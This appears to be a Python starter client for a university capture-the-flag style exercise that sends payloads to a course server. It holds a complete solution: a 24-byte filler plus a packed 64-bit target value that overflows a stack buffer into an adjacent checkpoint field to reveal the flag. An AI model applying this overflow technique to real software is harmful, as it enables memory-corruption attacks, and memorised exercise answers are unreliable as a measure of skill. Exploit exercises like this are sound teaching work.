"""Windows-friendly starter client. Run with: py client.py"""
import json
import struct
from urllib.request import Request, urlopen

BASE_URL = "https://pebble.dcs.gla.ac.uk:5011"


def get_info():
    with urlopen(BASE_URL + "/info") as response:
        return json.load(response)


def run(payload):
    request = Request(BASE_URL + "/run",
                      data=json.dumps({"payload_hex": payload.hex()}).encode(),
                      headers={"Content-Type": "application/json"}, method="POST")
    with urlopen(request) as response:
        return json.load(response)


def p64(value):
    """Encode a 64-bit value in the little-endian order used by x86-64."""
    return struct.pack("<Q", value)


if __name__ == "__main__":
    print("Service information:")
    print(json.dumps(get_info(), indent=2))

# challenge.c defines:
#     typedef struct {
#       char note[24];
#       uint64_t checkpoint;
#     } frame_t;
# So bytes 0-23 of our payload land in note (filler, content doesn't matter)

# and bytes 24-31 land in checkpoint, which must equal TARGET to get the flag:
#   #define TARGET 0x514f5041524b4d55ULL
#   if (frame.checkpoint == TARGET) show_flag();
    payload = b"A" * 24                         # fills note[24]
    target_value = p64(0x514f5041524b4d55)      # these 8 bytes land right in checkpoint
    print(run(payload + target_value))
